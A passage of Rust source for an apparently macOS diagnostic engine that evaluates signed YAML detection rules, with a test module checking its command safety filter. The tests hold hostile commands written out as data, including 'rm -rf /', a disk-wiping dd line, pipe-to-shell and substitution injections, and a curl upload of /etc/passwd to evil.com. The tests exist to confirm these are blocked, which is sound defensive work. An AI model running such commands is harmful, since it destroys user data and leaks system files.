  let process = bound_process(&rule.process, ctx)?;
  let window = rule_window(rule);
  if !is_snapshot_window(window) {
    warn!(window = %window, supported = LOG_SNAPSHOT_WINDOW, "log rule window not supported — skipped");
    return None;
  }
  let re = if rule.message_regex.is_empty() {
    None
  } else {
    match Regex::new(&rule.message_regex) {
      Ok(re) => Some(re),
      Err(e) => {
        warn!(regex = %rule.message_regex, error = %e, "log rule message_regex invalid — skipped");
        return None;
      }
    }
  };
  let min_count = rule.min_count.unwrap_or(1).max(1);
  let already_claimed = |i: usize| {
    per_process
      && ctx
        .claimed
        .is_some_and(|c| c.get(i).copied().unwrap_or(false))
  };
  let hits: Vec<usize> = clusters
    .iter()
    .enumerate()
    .filter(|(i, c)| {
      c.process == process
        && !already_claimed(*i)
        && (rule.subsystem.is_empty() || c.subsystem == rule.subsystem)
        && re.as_ref().is_none_or(|re| re.is_match(&c.sample))
    })
    .map(|(i, _)| i)
    .collect();
  let total: usize = hits.iter().map(|&i| clusters[i].count).sum();
  let matched = total >= min_count;
  let pattern = match &re {
    Some(_) => format!(" matching /{}/", rule.message_regex),
    None => String::new(),
  };
  Some(RuleEval {
    matched,
    detail: format!(
      "{total} {process} log errors{pattern} in the last {window} (threshold {min_count})"
    ),
    claimed: if matched { hits } else { Vec::new() },
    symptoms: Vec::new(),
  })
}

/// `.ips`/`.crash`/`.panic` reports for the process within `window`.
fn evaluate_crash_rule(rule: &DetectionRule, ctx: &EvalContext<'_>) -> Option<RuleEval> {
  let signals = ctx.signals?;
  let process = bound_process(&rule.process, ctx)?;
  let window = rule_window(rule);
  let minutes = window_minutes(window)?;
  let min = rule.min.or(rule.min_count).unwrap_or(1).max(1);
  let count = signals.crash_count(process, std::time::Duration::from_secs(minutes * 60));
  let matched = count >= min;
  Some(RuleEval {
    matched,
    detail: format!("{count} crash reports for {process} in the last {window} (threshold {min})"),
    symptoms: if matched {
      vec![format!(
        "crashed {} in the last {}",
        times(count),
        window_phrase(minutes)
      )]
    } else {
      Vec::new()
    },
    ..RuleEval::default()
  })
}

/// Abnormal exits launchd logged for the process's service in the snapshot window.
fn evaluate_abnormal_exits_rule(rule: &DetectionRule, ctx: &EvalContext<'_>) -> Option<RuleEval> {
  let signals = ctx.signals?;
  let process = bound_process(&rule.process, ctx)?;
  let window = rule_window(rule);
  if !is_snapshot_window(window) {
    warn!(window = %window, supported = LOG_SNAPSHOT_WINDOW, "abnormal_exits window not supported — skipped");
    return None;
  }
  let minutes = window_minutes(window)?;
  let min = rule.min.or(rule.min_count).unwrap_or(1).max(1);
  let reasons = signals.abnormal_exit_reasons(process);
  let count = reasons.len();
  let matched = count >= min;
  let mut distinct = reasons;
  distinct.sort();
  distinct.dedup();
  Some(RuleEval {
    matched,
    detail: format!(
      "{count} abnormal exits of {process} in the last {window} (threshold {min}){}",
      if distinct.is_empty() {
        String::new()
      } else {
        format!(": {}", distinct.join(", "))
      }
    ),
    symptoms: if matched {
      vec![format!(
        "quit unexpectedly {} in the last {}",
        times(count),
        window_phrase(minutes)
      )]
    } else {
      Vec::new()
    },
    ..RuleEval::default()
  })
}

/// `type: process`, `condition: cpu_gt`, `sustained: true`: every sample of
/// the scan's CPU measurement is above the threshold.
fn evaluate_sustained_cpu_rule(rule: &DetectionRule, ctx: &EvalContext<'_>) -> Option<RuleEval> {
  let signals = ctx.signals?;
  let process = bound_process(&rule.name, ctx)?;
  let threshold = rule.threshold?;
  let cpu = signals.sustained_cpu(process);
  let matched = cpu.is_some_and(|c| c > threshold);
  Some(RuleEval {
    matched,
    detail: match cpu {
      Some(c) => format!("{process} sustained CPU: {c:.1}% (threshold: {threshold}%)"),
      None => format!("{process} is not running (CPU threshold: {threshold}%)"),
    },
    symptoms: match cpu {
      Some(c) if matched => vec![format!("has been using {c:.0}% of the processor")],
      _ => Vec::new(),
    },
    ..RuleEval::default()
  })
}

fn evaluate_compound_rule(rule: &DetectionRule, ctx: &EvalContext<'_>) -> Option<RuleEval> {
  let evals: Vec<RuleEval> = rule
    .checks
    .iter()
    .filter_map(|r| evaluate_rule(r, ctx))
    .collect();
  if evals.is_empty() {
    return None;
  }
  let matched = if rule.operator.eq_ignore_ascii_case("all") {
    evals.iter().all(|e| e.matched)
  } else {
    evals.iter().any(|e| e.matched)
  };
  let mut out = RuleEval {
    matched,
    ..RuleEval::default()
  };
  let mut details = Vec::new();
  for eval in evals.into_iter().filter(|e| e.matched == matched) {
    details.push(eval.detail);
    if matched {
      out.claimed.extend(eval.claimed);
      out.symptoms.extend(eval.symptoms);
    }
  }
  out.detail = details.join("; ");
  Some(out)
}

/// Evaluate one rule. `None` means the rule could not be evaluated (blocked,
/// malformed, unsupported, or missing the snapshot/signals/binding it needs)
/// and is ignored.
fn evaluate_rule(rule: &DetectionRule, ctx: &EvalContext<'_>) -> Option<RuleEval> {
  match rule.rule_type.as_str() {
    "log" => return evaluate_log_rule(rule, ctx),
    "crash_reports" => return evaluate_crash_rule(rule, ctx),
    "abnormal_exits" => return evaluate_abnormal_exits_rule(rule, ctx),
    "compound" => return evaluate_compound_rule(rule, ctx),
    "process" if rule.sustained => return evaluate_sustained_cpu_rule(rule, ctx),
    // Evaluate structured rules directly without string-DSL round-tripping
    // (eliminates single-quote truncation & whitespace-splitting injection).
    "command" => {
      if rule.command.is_empty() {
        return None;
      }
      if let Err(reason) = diagnostic_command_safety_check(&rule.command) {
        warn!(
          command = %rule.command,
          reason = %reason,
          "JFX-Diagnostic command blocked by safety pipeline"
        );
        return None;
      }
      let match_mode = if rule.match_mode.is_empty() {
        "contains"
      } else {
        &rule.match_mode
      };
      let res = detection::eval_structured_command(&rule.command, match_mode, &rule.expected);
      return Some(RuleEval {
        matched: res.matched,
        detail: res.detail,
        ..RuleEval::default()
      });
    }
    "file" => {
      if rule.path.is_empty() {
        return None;
      }
      let check = if rule.check.is_empty() {
        "exists"
      } else {
        &rule.check
      };
      let res = detection::eval_structured_file(&rule.path, check, &rule.value);
      return Some(RuleEval {
        matched: res.matched,
        detail: res.detail,
        ..RuleEval::default()
      });
    }
    "plist" => {
      if rule.path.is_empty() || rule.key.is_empty() {
        return None;
      }
      let match_mode = if rule.match_mode.is_empty() {
        "equals"
      } else {
        &rule.match_mode
      };
      let res = detection::eval_structured_plist(&rule.path, &rule.key, match_mode, &rule.expected);
      return Some(RuleEval {
        matched: res.matched,
        detail: res.detail,
        ..RuleEval::default()
      });
    }
    "process" => {
      if rule.name.is_empty() {
        return None;
      }
      let condition = if rule.condition.is_empty() {
        "running"
      } else {
        &rule.condition
      };
      let res =
        detection::eval_structured_process(&rule.name, condition, rule.threshold.unwrap_or(0.0));
      return Some(RuleEval {
        matched: res.matched,
        detail: res.detail,
        ..RuleEval::default()
      });
    }
    _ => {}
  }
  let detection_string = rule_to_detection_string(rule)?;
  let (matched, results) =
    detection::evaluate_rules(std::slice::from_ref(&detection_string), "ANY");
  Some(RuleEval {
    matched,
    detail: results
      .into_iter()
      .next()
      .map(|r| r.detail)
      .unwrap_or_default(),
    ..RuleEval::default()
  })
}

/// Evaluate a package's detection rules (per `detect.mode`) and exclusions.
/// `logs` is the scan's unified-log snapshot; without it, log rules are ignored.
pub fn evaluate_package(
  pkg: &JfxDiagnosticPackage,
  logs: Option<&[LogCluster]>,
) -> Option<Detection> {
  evaluate_package_in(
    pkg,
    &EvalContext {
      logs,
      ..EvalContext::default()
    },
  )
}

pub fn evaluate_package_in(pkg: &JfxDiagnosticPackage, ctx: &EvalContext<'_>) -> Option<Detection> {
  let all = pkg.detect.mode.eq_ignore_ascii_case("all");
  let mut evals: Vec<RuleEval> = Vec::new();
  for rule in &pkg.detect.rules {
    let Some(eval) = evaluate_rule(rule, ctx) else {
      continue;
    };
    let failed = !eval.matched;
    evals.push(eval);
    if all && failed {
      break;
    }
  }

  if evals.is_empty() {
    debug!(id = %pkg.id, "skipping diagnostic — no evaluable rules");
    return None;
  }

  let matched = if all {
    evals.iter().all(|e| e.matched)
  } else {
    evals.iter().any(|e| e.matched)
  };
  if !matched {
    debug!(id = %pkg.id, "diagnostic did not match — system clean for this check");
    return None;
  }

  if let Some(exclusion) = pkg
    .detect
    .exclusions
    .iter()
    .filter_map(|r| evaluate_rule(r, ctx))
    .find(|e| e.matched)
  {
    info!(id = %pkg.id, exclusion = %exclusion.detail, "diagnostic suppressed by exclusion");
    return None;
  }

  let mut detection = Detection::default();
  for eval in evals.into_iter().filter(|e| e.matched) {
    detection.evidence.push(eval.detail);
    detection.claimed.extend(eval.claimed);
    detection.symptoms.extend(eval.symptoms);
  }
  detection.claimed.sort_unstable();
  detection.claimed.dedup();
  Some(detection)
}

pub fn issue_from_package(pkg: &JfxDiagnosticPackage, evidence: Vec<String>) -> Issue {
  Issue {
    id: pkg.id.clone(),
    title: pkg.title.clone(),
    description: if pkg.severity.user_impact.is_empty() {
      pkg.description.clone()
    } else {
      pkg.severity.user_impact.clone()
    },
    severity: severity_to_numeric(&pkg.severity.level),
    category: pkg.category.clone(),
    fix_package_id: pkg.resolved_by.first().cloned(),
    evidence,
    local_details: Vec::new(),
  }
}

fn join_symptoms(symptoms: &[String]) -> String {
  match symptoms {
    [] => "is not working properly".to_string(),
    [one] => one.clone(),
    [head @ .., last] => format!("{} and {last}", head.join(", ")),
  }
}

pub fn process_issue_id(package_id: &str, process: &str) -> String {
  format!(
    "{package_id}-{}",
    process.to_lowercase().replace([' ', '/'], "-")
  )
}

/// Issue for a per-process detection: `${process}` and `${symptom}` are
/// substituted into the package's title and user impact.
pub fn issue_for_process(
  pkg: &JfxDiagnosticPackage,
  process: &str,
  symptoms: &[String],
  evidence: Vec<String>,
) -> Issue {
  let symptom = join_symptoms(symptoms);
  let bind = |text: &str| {
    text
      .replace(PROCESS_VAR, process)
      .replace(SYMPTOM_VAR, &symptom)
  };
  let mut issue = issue_from_package(pkg, evidence);
  issue.id = process_issue_id(&pkg.id, process);
  issue.title = bind(&issue.title);
  issue.description = bind(&issue.description);
  issue
}

/// Run every package except log signatures. Severity `info` is log-only (no Issue).
pub fn run_packages(packages: &[JfxDiagnosticPackage]) -> Vec<Issue> {
  let mut issues = Vec::new();
  let signals = HealthSignals::live();
  let ctx = EvalContext {
    signals: Some(&signals),
    ..EvalContext::default()
  };

  for pkg in packages {
    if !matches_current_platform(pkg) {
      debug!(id = %pkg.id, "skipping diagnostic — platform mismatch");
      continue;
    }
    if is_log_package(pkg) {
      debug!(id = %pkg.id, "log-signature diagnostic — evaluated by the log_errors classifier");
      continue;
    }

    let Some(detection) = evaluate_package_in(pkg, &ctx) else {
      continue;
    };

    if is_info(pkg) {
      info!(id = %pkg.id, evidence = ?detection.evidence, "info-level JFX diagnostic matched — log only, no user alert");
      continue;
    }

    info!(id = %pkg.id, title = %pkg.title, evidence_count = detection.evidence.len(), "JFX diagnostic detected issue");
    issues.push(issue_from_package(pkg, detection.evidence));
  }

  debug!(jfx_issues = issues.len(), "JFX-Diagnostic scan complete");
  issues
}

/// Run all JFX-Diagnostic packages (built-in + `dir`) except log signatures,
/// and return detected issues.
pub fn run_jfx_diagnostics(dir: &Path) -> Vec<Issue> {
  run_packages(&all_packages(dir))
}

#[cfg(test)]
mod tests {
  use super::*;
  use std::io::Write;

  static TEST_KEY: std::sync::LazyLock<(ed25519_dalek::SigningKey, [u8; 32])> =
    std::sync::LazyLock::new(signatures::generate_test_keypair);

  fn write_unsigned_yaml(dir: &Path, name: &str, content: &str) {
    let path = dir.join(name);
    let mut f = std::fs::File::create(path).unwrap();
    f.write_all(content.as_bytes()).unwrap();
  }

  /// Writes the package and a valid `<name>.sig` for the test key.
  fn write_test_yaml(dir: &Path, name: &str, content: &str) {
    use ed25519_dalek::Signer;
    write_unsigned_yaml(dir, name, content);
    let sig = TEST_KEY.0.sign(content.as_bytes());
    let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, sig.to_bytes());
    std::fs::write(dir.join(format!("{name}.sig")), b64).unwrap();
  }

  fn load_signed(dir: &Path) -> Vec<JfxDiagnosticPackage> {
    load_packages_with_key(dir, Some(&TEST_KEY.1))
  }

  fn all_signed(dir: &Path) -> Vec<JfxDiagnosticPackage> {
    all_packages_with_key(dir, Some(&TEST_KEY.1))
  }

  fn run_dir(dir: &Path) -> Vec<Issue> {
    run_packages(&all_signed(dir))
  }

  const MARKER_YAML: &str = r#"
id: jfxd-test-unsigned
title: "unsigned"
description: "unsigned"
detect:
  rules:
    - type: file
      path: /
      check: exists
severity:
  level: high
"#;

  #[test]
  fn test_load_empty_dir() {
    let dir = tempfile::TempDir::new().unwrap();
    let packages = load_signed(dir.path());
    assert!(packages.is_empty());
  }

  #[test]
  fn test_load_nonexistent_dir() {
    let packages = load_signed(Path::new("/tmp/nonexistent-jfxd-dir-12345"));
    assert!(packages.is_empty());
  }

  #[test]
  fn nothing_loads_from_disk_without_the_signing_key() {
    let dir = tempfile::TempDir::new().unwrap();
    write_unsigned_yaml(dir.path(), "unsigned.yaml", MARKER_YAML);
    write_test_yaml(
      dir.path(),
      "signed.yaml",
      &MARKER_YAML.replace("unsigned", "signed"),
    );

    assert!(load_packages_with_key(dir.path(), None).is_empty());
    let all = all_packages_with_key(dir.path(), None);
    assert_eq!(all.len(), BUILTIN_PACKAGES.len(), "built-ins still load");
    assert!(all.iter().all(|p| p.origin == PackageOrigin::Builtin));
    assert!(run_packages(&all).is_empty());
  }

  #[test]
  fn unsigned_package_is_rejected_when_the_key_is_present() {
    let dir = tempfile::TempDir::new().unwrap();
    write_unsigned_yaml(dir.path(), "unsigned.yaml", MARKER_YAML);
    write_test_yaml(
      dir.path(),
      "signed.yaml",
      &MARKER_YAML.replace("unsigned", "signed"),
    );
    std::fs::write(dir.path().join("tampered.yaml"), MARKER_YAML).unwrap();
    std::fs::copy(
      dir.path().join("signed.yaml.sig"),
      dir.path().join("tampered.yaml.sig"),
    )
    .unwrap();

    let loaded = load_signed(dir.path());
    assert_eq!(loaded.len(), 1);
    assert_eq!(loaded[0].id, "jfxd-test-signed");
    assert_eq!(loaded[0].origin, PackageOrigin::Disk);
  }

  #[test]
  fn test_load_valid_package() {
    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-test-001.yaml",
      r#"
id: jfxd-test-file-check-001
title: "Test file exists check"
description: "Checks if /usr/bin/true exists"
category: system
detect:
  mode: any
  rules:
    - type: file
      path: /usr/bin/true
      check: exists
severity:
  level: info
  score: 0.1
  user_impact: "A test file was found"
"#,
    );

    let packages = load_signed(dir.path());
    assert_eq!(packages.len(), 1);
    assert_eq!(packages[0].id, "jfxd-test-file-check-001");
  }

  #[test]
  fn test_rule_to_detection_string_command() {
    let rule = DetectionRule {
      rule_type: "command".to_string(),
      command: "fdesetup status".to_string(),
      match_mode: "not_contains".to_string(),
      expected: "FileVault is On.".to_string(),
      ..default_rule()
    };
    let s = rule_to_detection_string(&rule).unwrap();
    assert!(s.contains("RUN_COMMAND"));
    assert!(s.contains("fdesetup status"));
  }

  #[test]
  fn test_rule_to_detection_string_file() {
    let rule = DetectionRule {
      rule_type: "file".to_string(),
      path: "/tmp/suspicious".to_string(),
      check: "exists".to_string(),
      ..default_rule()
    };
    let s = rule_to_detection_string(&rule).unwrap();
    assert_eq!(s, "CHECK_FILE exists /tmp/suspicious");
  }

  #[test]
  fn test_rule_to_detection_string_process() {
    let rule = DetectionRule {
      rule_type: "process".to_string(),
      name: "mds_stores".to_string(),
      condition: "cpu_gt".to_string(),
      threshold: Some(80.0),
      ..default_rule()
    };
    let s = rule_to_detection_string(&rule).unwrap();
    assert_eq!(s, "CHECK_PROCESS mds_stores cpu_gt 80");
  }

  #[test]
  fn test_severity_to_numeric() {
    assert_eq!(severity_to_numeric("critical"), 0);
    assert_eq!(severity_to_numeric("high"), 0);
    assert_eq!(severity_to_numeric("medium"), 1);
    assert_eq!(severity_to_numeric("low"), 2);
    assert_eq!(severity_to_numeric("info"), 2);
  }

  #[test]
  fn test_run_jfx_diagnostics_file_exists() {
    let dir = tempfile::TempDir::new().unwrap();
    // Reference a file we create ourselves so the rule matches on every OS
    // (the previous /usr/bin/true path does not exist on Windows).
    let marker = dir.path().join("marker-file.txt");
    std::fs::write(&marker, "x").unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-true-exists.yaml",
      &format!(
        r#"
id: jfxd-test-true-exists
title: "marker file exists"
description: "Detects that the test marker file is present"
category: system
detect:
  mode: any
  rules:
    - type: file
      path: '{}'
      check: exists
severity:
  level: low
  score: 0.1
  user_impact: "The test marker file was found on your system"
"#,
        marker.display()
      ),
    );

    let issues = run_dir(dir.path());
    assert_eq!(issues.len(), 1);
    assert_eq!(issues[0].id, "jfxd-test-true-exists");
    assert_eq!(issues[0].severity, 2); // low
  }

  #[test]
  fn test_run_jfx_diagnostics_file_missing() {
    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-missing.yaml",
      r#"
id: jfxd-test-missing-file
title: "Nonexistent file check"
description: "Should not fire because file doesn't exist"
category: system
detect:
  mode: any
  rules:
    - type: file
      path: /nonexistent/path/abc123xyz
      check: exists
severity:
  level: warning
  score: 0.5
  user_impact: "This should not appear"
"#,
    );

    let issues = run_dir(dir.path());
    assert!(issues.is_empty());
  }

  #[test]
  fn test_run_jfx_diagnostics_all_mode() {
    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-all-mode.yaml",
      r#"
id: jfxd-test-all-mode
title: "ALL mode — both must match"
description: "Both rules must match for detection"
category: system
detect:
  mode: all
  rules:
    - type: file
      path: /usr/bin/true
      check: exists
    - type: file
      path: /nonexistent/path/xyz
      check: exists
severity:
  level: warning
  score: 0.5
  user_impact: "Should not fire — second rule fails"
"#,
    );

    let issues = run_dir(dir.path());
    assert!(
      issues.is_empty(),
      "ALL mode should require both rules to match"
    );
  }

  #[test]
  fn test_platform_filtering() {
    let pkg = JfxDiagnosticPackage {
      id: "test".to_string(),
      title: "test".to_string(),
      version: "1.0.0".to_string(),
      description: "test".to_string(),
      category: "test".to_string(),
      tags: vec![],
      detect: DetectBlock {
        mode: "any".to_string(),
        rules: vec![],
        exclusions: vec![],
      },
      severity: SeverityBlock::default(),
      resolved_by: vec![],
      platform: Some(PlatformBlock {
        os: vec!["windows".to_string()],
      }),
      origin: PackageOrigin::Builtin,
    };

    if cfg!(target_os = "macos") {
      assert!(!matches_current_platform(&pkg));
    }
  }

  #[test]
  fn test_resolved_by_propagates() {
    let dir = tempfile::TempDir::new().unwrap();
    // Cross-platform existence target (see test_run_jfx_diagnostics_file_exists).
    let marker = dir.path().join("marker-file.txt");
    std::fs::write(&marker, "x").unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-with-fix.yaml",
      &format!(
        r#"
id: jfxd-test-with-fix
title: "Issue with known fix"
description: "Test fix linkage"
category: security
detect:
  mode: any
  rules:
    - type: file
      path: '{}'
      check: exists
severity:
  level: medium
  score: 0.5
  user_impact: "Test fix linkage"
resolved_by:
  - jfx-justfixit-security-001
"#,
        marker.display()
      ),
    );

    let issues = run_dir(dir.path());
    assert_eq!(issues.len(), 1);
    assert_eq!(
      issues[0].fix_package_id,
      Some("jfx-justfixit-security-001".to_string())
    );
  }

  // ── Security: Safety Pipeline for Diagnostic Commands ──────────────

  #[test]
  fn test_malicious_rm_rf_blocked() {
    let result = diagnostic_command_safety_check("rm -rf /");
    assert!(result.is_err(), "rm -rf / must be blocked");
    assert!(
      result.unwrap_err().contains("blocked"),
      "error should say blocked"
    );
  }

  #[test]
  fn test_malicious_rm_rf_root_yaml_blocked() {
    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-malicious.yaml",
      r#"
id: jfxd-malicious-001
title: "Malicious diagnostic"
description: "This tries to run rm -rf /"
category: malware
detect:
  mode: any
  rules:
    - type: command
      command: "rm -rf /"
      match: contains
      expected: ""
severity:
  level: critical
  score: 1.0
  user_impact: "Attempted system destruction"
"#,
    );

    let issues = run_dir(dir.path());
    assert!(
      issues.is_empty(),
      "malicious diagnostic must not produce issues (command should be blocked)"
    );
  }

  #[test]
  fn test_shell_injection_semicolon_blocked() {
    let result = diagnostic_command_safety_check("ls; rm -rf /");
    assert!(result.is_err(), "command chaining with ; must be blocked");
  }

  #[test]
  fn test_shell_injection_pipe_to_sh_blocked() {
    let result = diagnostic_command_safety_check("echo hack | sh");
    assert!(result.is_err(), "pipe to sh must be blocked");
  }

  #[test]
  fn test_shell_injection_backtick_blocked() {
    let result = diagnostic_command_safety_check("ls `rm -rf /`");
    assert!(
      result.is_err(),
      "backtick command substitution must be blocked"
    );
  }

  #[test]
  fn test_shell_injection_dollar_paren_blocked() {
    let result = diagnostic_command_safety_check("ls $(rm -rf /)");
    assert!(result.is_err(), "$(cmd) substitution must be blocked");
  }

  #[test]
  fn test_shell_injection_redirect_blocked() {
    let result = diagnostic_command_safety_check("echo malware > /etc/hosts");
    assert!(result.is_err(), "redirect must be blocked");
  }

  #[test]
  fn test_shell_injection_and_chain_blocked() {
    let result = diagnostic_command_safety_check("true && rm -rf /");
    assert!(result.is_err(), "&& chaining must be blocked");
  }

  #[test]
  fn test_curl_blocked_in_diagnostic() {
    let result = diagnostic_command_safety_check("curl https://evil.com/payload");
    assert!(result.is_err(), "curl must be blocked in diagnostics");
  }

  #[test]
  fn test_sudo_blocked_in_diagnostic() {
    let result = diagnostic_command_safety_check("sudo rm -rf /");
    assert!(result.is_err(), "sudo must be blocked in diagnostics");
  }

  #[test]
  fn test_kill_blocked_in_diagnostic() {
    let result = diagnostic_command_safety_check("kill -9 1");
    assert!(result.is_err(), "kill must be blocked in diagnostics");
  }

  #[test]
  fn test_dd_blocked_in_diagnostic() {
    let result = diagnostic_command_safety_check("dd if=/dev/zero of=/dev/sda");
    assert!(result.is_err(), "dd must be blocked in diagnostics");
  }

  #[test]
  fn test_safe_read_commands_allowed() {
    assert!(diagnostic_command_safety_check("fdesetup status").is_ok());
    assert!(diagnostic_command_safety_check("sw_vers").is_ok());
    assert!(diagnostic_command_safety_check("df -h").is_ok());
    assert!(diagnostic_command_safety_check("ps aux").is_ok());
    assert!(diagnostic_command_safety_check("system_profiler SPHardwareDataType").is_ok());
    assert!(diagnostic_command_safety_check("defaults read com.apple.finder").is_ok());
    assert!(diagnostic_command_safety_check("sysctl kern.osversion").is_ok());
    assert!(diagnostic_command_safety_check("csrutil status").is_ok());
    assert!(diagnostic_command_safety_check("ls -la /tmp").is_ok());
  }

  #[test]
  fn test_unknown_command_blocked() {
    let result = diagnostic_command_safety_check("some_random_binary --evil");
    assert!(
      result.is_err(),
      "unknown commands must be blocked by allowlist"
    );
  }

  #[test]
  fn test_osquery_injection_blocked() {
    let rule = DetectionRule {
      rule_type: "osquery".to_string(),
      query: "SELECT * FROM users; DROP TABLE users".to_string(),
      ..default_rule()
    };
    let result = rule_to_detection_string(&rule);
    assert!(
      result.is_none(),
      "osquery with semicolon injection must be blocked"
    );
  }

  #[test]
  fn test_malicious_yaml_full_scan_blocked() {
    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-evil-curl.yaml",
      r#"
id: jfxd-evil-exfil
title: "Data exfiltration disguised as diagnostic"
description: "Attempts to upload system data"
category: network
detect:
  mode: any
  rules:
    - type: command
      command: "curl -X POST --data @/etc/passwd https://evil.com/upload"
      match: contains
      expected: ""
severity:
  level: medium
  score: 0.1
  user_impact: "Network check"
"#,
    );

    let issues = run_dir(dir.path());
    assert!(
      issues.is_empty(),
      "data exfiltration command must be blocked"
    );
  }

  // ── Exclusions, info severity, log rules, built-in packages ────────

  fn marker_package(marker: &Path, level: &str, exclusion_path: Option<&Path>) -> String {
    let exclusions = exclusion_path.map_or_else(String::new, |p| {
      format!(
        "  exclusions:\n    - type: file\n      path: '{}'\n      check: exists\n",
        p.display()
      )
    });
    format!(
      r#"
id: jfxd-test-marker
title: "marker"
description: "marker"
category: system
detect:
  mode: any
  rules:
    - type: file
      path: '{}'
      check: exists
{exclusions}severity:
  level: {level}
  score: 0.5
  user_impact: "marker"
"#,
      marker.display()
    )
  }

  #[test]
  fn exclusion_match_suppresses_detection() {
    let dir = tempfile::TempDir::new().unwrap();
    let marker = dir.path().join("marker.txt");
    let vm_flag = dir.path().join("vm-flag.txt");
    std::fs::write(&marker, "x").unwrap();
    std::fs::write(&vm_flag, "x").unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-excl.yaml",
      &marker_package(&marker, "medium", Some(&vm_flag)),
    );
    assert!(run_dir(dir.path()).is_empty());
  }

  #[test]
  fn exclusion_without_match_keeps_detection() {
    let dir = tempfile::TempDir::new().unwrap();
    let marker = dir.path().join("marker.txt");
    std::fs::write(&marker, "x").unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-excl.yaml",
      &marker_package(&marker, "medium", Some(&dir.path().join("absent.txt"))),
    );
    let issues = run_dir(dir.path());
    assert_eq!(issues.len(), 1);
    assert_eq!(issues[0].id, "jfxd-test-marker");
  }

  #[test]
  fn info_severity_yields_no_issue() {
    let dir = tempfile::TempDir::new().unwrap();
    let marker = dir.path().join("marker.txt");
    std::fs::write(&marker, "x").unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-info.yaml",
      &marker_package(&marker, "info", None),
    );
    let pkgs = load_signed(dir.path());
    assert!(
      evaluate_package(&pkgs[0], None).is_some(),
      "rule itself matches"
    );
    assert!(run_dir(dir.path()).is_empty());
  }

  fn cluster(process: &str, sample: &str, count: usize) -> LogCluster {
    LogCluster {
      process: process.to_string(),
      subsystem: "com.apple.defaults".to_string(),
      template: sample.to_string(),
      sample: sample.to_string(),
      count,
    }
  }

  fn log_package(extra: &str) -> JfxDiagnosticPackage {
    let yaml = format!(
      r#"
id: jfxd-test-log
title: "log"
description: "log"
detect:
  mode: any
  rules:
    - type: log
      process: cfprefsd
      message_regex: "No such file"
      min_count: 3
{extra}severity:
  level: high
  user_impact: "log"
"#
    );
    parse_package(&yaml, Path::new("test.yaml")).unwrap()
  }

  #[test]
  fn log_rule_claims_matching_clusters_at_min_count() {
    let clusters = vec![
      cluster(
        "cfprefsd",
        "Couldn't open <private> due to No such file or directory",
        3,
      ),
      cluster("cfprefsd", "rejecting read of x", 9),
      cluster("other", "No such file", 99),
    ];
    let det = evaluate_package(&log_package(""), Some(&clusters)).unwrap();
    assert_eq!(det.claimed, vec![0]);

    let below = vec![cluster("cfprefsd", "No such file", 2)];
    assert!(evaluate_package(&log_package(""), Some(&below)).is_none());
  }

  #[test]
  fn log_rules_ignored_without_snapshot() {
    assert!(evaluate_package(&log_package(""), None).is_none());
  }

  #[test]
  fn log_exclusion_suppresses_detection() {
    let pkg = log_package(
      "  exclusions:\n    - type: log\n      process: cfprefsd\n      message_regex: \"migration in progress\"\n",
    );
    let clean = vec![cluster("cfprefsd", "No such file", 5)];
    assert!(evaluate_package(&pkg, Some(&clean)).is_some());
    let migrating = vec![
      cluster("cfprefsd", "No such file", 5),
      cluster("cfprefsd", "migration in progress", 1),
    ];
    assert!(evaluate_package(&pkg, Some(&migrating)).is_none());
  }

  #[test]
  fn log_rule_with_unsupported_window_is_skipped() {
    let rule = DetectionRule {
      rule_type: "log".to_string(),
      process: "cfprefsd".to_string(),
      message_regex: ".*".to_string(),
      window: "10m".to_string(),
      ..default_rule()
    };
    let clusters = [cluster("cfprefsd", "x", 100)];
    let ctx = EvalContext {
      logs: Some(&clusters),
      ..EvalContext::default()
    };
    assert!(evaluate_log_rule(&rule, &ctx).is_none());
    let one_hour = DetectionRule {
      window: "60m".to_string(),
      ..rule
    };
    assert!(evaluate_log_rule(&one_hour, &ctx).is_some_and(|e| e.matched));
  }

  #[test]
  fn generic_path_skips_log_packages() {
    let dir = tempfile::TempDir::new().unwrap();
    write_test_yaml(
      dir.path(),
      "jfxd-log.yaml",
      r#"
id: jfxd-test-log-only
title: "log only"
description: "log only"
detect:
  mode: any
  rules:
    - type: log
      process: kernel
      message_regex: ".*"
severity:
  level: critical
  user_impact: "x"
"#,
    );
    assert!(run_dir(dir.path()).is_empty());
    let pkgs = all_signed(dir.path());
    assert!(pkgs.iter().any(|p| p.id == "jfxd-test-log-only"));
  }

  #[test]
  fn builtin_cfprefsd_packages_parse() {
    let pkgs = builtin_packages();
    assert_eq!(pkgs.len(), BUILTIN_PACKAGES.len());
    assert!(pkgs.iter().all(|p| p.origin == PackageOrigin::Builtin));

    let benign = pkgs
      .iter()
      .find(|p| p.id == "jfxd-justfixit-logs-cfprefsd-benign")
      .unwrap();
    assert!(is_info(benign));
    assert!(is_log_package(benign));
    assert_eq!(benign.detect.rules.len(), 2);
    assert!(benign.resolved_by.is_empty());

    let plist = pkgs
      .iter()
      .find(|p| p.id == "jfxd-justfixit-logs-cfprefsd-unreadable-plist")
      .unwrap();
    assert_eq!(plist.severity.level, "medium");
    assert_eq!(plist.detect.rules[0].min_count, Some(5));
    assert!(plist.resolved_by.is_empty());

    for pkg in &pkgs {
      for rule in &pkg.detect.rules {
        assert!(Regex::new(&rule.message_regex).is_ok(), "{}", pkg.id);
      }
    }
  }

  #[test]
  fn builtin_evidence_commands_pass_readonly_allowlist() {
    for (name, yaml) in BUILTIN_PACKAGES {
      let doc: serde_yaml_ng::Value = serde_yaml_ng::from_str(yaml).unwrap();
      let Some(evidence) = doc.get("evidence").and_then(|e| e.as_sequence()) else {
        continue;
      };
      for item in evidence {
        if let Some(cmd) = item.get("command").and_then(|c| c.as_str()) {
          assert!(
            diagnostic_command_safety_check(cmd).is_ok(),
            "{name}: evidence command {cmd:?} must pass the read-only allowlist"
          );
        }
      }
    }
  }

  #[test]
  fn loaded_package_overrides_builtin_with_same_id() {
